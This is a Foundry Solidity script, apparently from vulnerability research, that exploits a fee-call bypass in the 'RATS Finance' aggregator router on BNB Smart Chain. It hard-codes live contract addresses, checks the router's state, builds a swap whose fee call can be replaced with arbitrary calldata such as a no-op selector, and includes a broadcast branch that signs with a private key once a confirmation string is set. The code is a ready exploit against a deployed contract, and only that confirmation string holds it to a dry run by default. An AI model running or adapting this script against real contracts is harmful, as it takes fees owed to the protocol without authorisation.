// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IRatsRouter {
    struct SwapQuote {
        address tokenIn;
        address tokenOut;
        uint256 amountIn;
        uint256 swapAmountIn;
        uint256 feeAmountIn;
        uint256 minAmountOut;
        uint256 deadline;
    }
    struct SwapCall {
        address target;
        address spender;
        bytes data;
    }
    function swap(SwapQuote calldata quote, SwapCall calldata swapCall, SwapCall calldata feeCall, address proposedInviter)
        external
        payable
        returns (uint256 amountOut);
    function status() external view returns (uint8);
    function owner() external view returns (address);
    function feeBps() external view returns (uint16);
    function referral() external view returns (address);
    function isSwapTarget(address) external view returns (bool);
    function isSwapSpender(address) external view returns (bool);
    function totalFeesBnb() external view returns (uint256);
    function swapCount() external view returns (uint256);
    function isBlockedToken(address) external view returns (bool);
}

/// EX-231 RATS Finance Aggregator feeCall bypass — guarded broadcast template.
/// Verdict: NO-GO (own-swap fee avoidance only; no absolute positive cycle).
/// Default mode is DRY RUN: preflight reads only; no signature/broadcast.
contract RatsFeeBypass is Script {
    address constant ROUTER = 0x5aFF6048F8ab4b8418456664d1c89df785C2A247;
    address constant OKX_ROUTER = 0x5994814f2C4040b863A0125A45DE152a8c2A4DEc;
    address constant OKX_SPENDER = 0x2c34A2Fb1d0b4f55de51E1d0bDEfaDDce6b7cDD6;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;

    function run() external {
        // RPC_URL is read from env and also passed by run.sh as --rpc-url.
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "EX231: RPC_URL env required");

        // ---- Preflight reads against pinned/live BSC state ----
        require(IRatsRouter(ROUTER).status() == 0, "EX231 abort: router not Live");
        uint16 feeBps = IRatsRouter(ROUTER).feeBps();
        require(feeBps == 80, "EX231 abort: unexpected feeBps");
        require(IRatsRouter(ROUTER).owner() != address(0), "EX231 abort: no owner");
        require(IRatsRouter(ROUTER).isSwapTarget(OKX_ROUTER), "EX231 abort: OKX target not allowlisted");
        require(IRatsRouter(ROUTER).isSwapSpender(OKX_SPENDER), "EX231 abort: OKX spender not allowlisted");
        require(!IRatsRouter(ROUTER).isBlockedToken(WBNB), "EX231 abort: WBNB blocked");
        require(!IRatsRouter(ROUTER).isBlockedToken(USDT), "EX231 abort: USDT blocked");

        uint256 amountIn = vm.envOr("AMOUNT_IN", uint256(10 ether));
        uint256 swapAmount = vm.envOr("SWAP_AMOUNT", (amountIn * 992) / 1000);
        uint256 feeAmount = vm.envOr("FEE_AMOUNT", amountIn - swapAmount);
        uint256 minAmountOut = vm.envOr("MIN_AMOUNT_OUT", uint256(0));
        uint256 deadline = vm.envOr("DEADLINE", block.timestamp + 3600);

        // Default data is the allowlisted OKX DexRouter.owner() view selector (no-op, spends 0 tokens).
        // For a real swap, supply SWAP_CALL_DATA from a fresh Rats/OKX quote and FEE_CALL_DATA.
        bytes memory swapData = vm.envOr("SWAP_CALL_DATA", bytes(hex"8da5cb5b"));
        bytes memory feeData = vm.envOr("FEE_CALL_DATA", bytes(hex"8da5cb5b"));

        IRatsRouter.SwapQuote memory quote = IRatsRouter.SwapQuote({
            tokenIn: WBNB,
            tokenOut: USDT,
            amountIn: amountIn,
            swapAmountIn: swapAmount,
            feeAmountIn: feeAmount,
            minAmountOut: minAmountOut,
            deadline: deadline
        });
        IRatsRouter.SwapCall memory swapCall =
            IRatsRouter.SwapCall({target: OKX_ROUTER, spender: OKX_SPENDER, data: swapData});
        IRatsRouter.SwapCall memory feeCall =
            IRatsRouter.SwapCall({target: OKX_ROUTER, spender: OKX_SPENDER, data: feeData});

        console2.log("EX231 preflight OK. router:", ROUTER);
        console2.log("status(Live=0):", uint256(IRatsRouter(ROUTER).status()));
        console2.log("feeBps:", uint256(feeBps));
        console2.log("referral(empty is not an abort; swaps still work):", IRatsRouter(ROUTER).referral());
        console2.log("swapCount:", IRatsRouter(ROUTER).swapCount());
        console2.log("totalFeesBnb:", IRatsRouter(ROUTER).totalFeesBnb());
        console2.log("quote.amountIn:", amountIn);
        console2.log("quote.swapAmountIn:", swapAmount);
        console2.log("quote.feeAmountIn:", feeAmount);

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        bool confirmed = keccak256(bytes(confirm)) == keccak256(bytes("YES_I_UNDERSTAND_EX231"));
        if (!confirmed) {
            console2.log("EX231 DRY RUN: no transaction built/signed/broadcast.");
            console2.log("To broadcast on your own machine set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX231, PRIVATE_KEY, RPC_URL.");
            return;
        }

        // ---- Explicit broadcast branch ----
        uint256 pk = vm.envUint("PRIVATE_KEY");
        vm.startBroadcast(pk);
        uint256 amountOut = IRatsRouter(ROUTER).swap(quote, swapCall, feeCall, address(0));
        vm.stopBroadcast();
        console2.log("EX231 broadcast swap amountOut:", amountOut);
    }
}
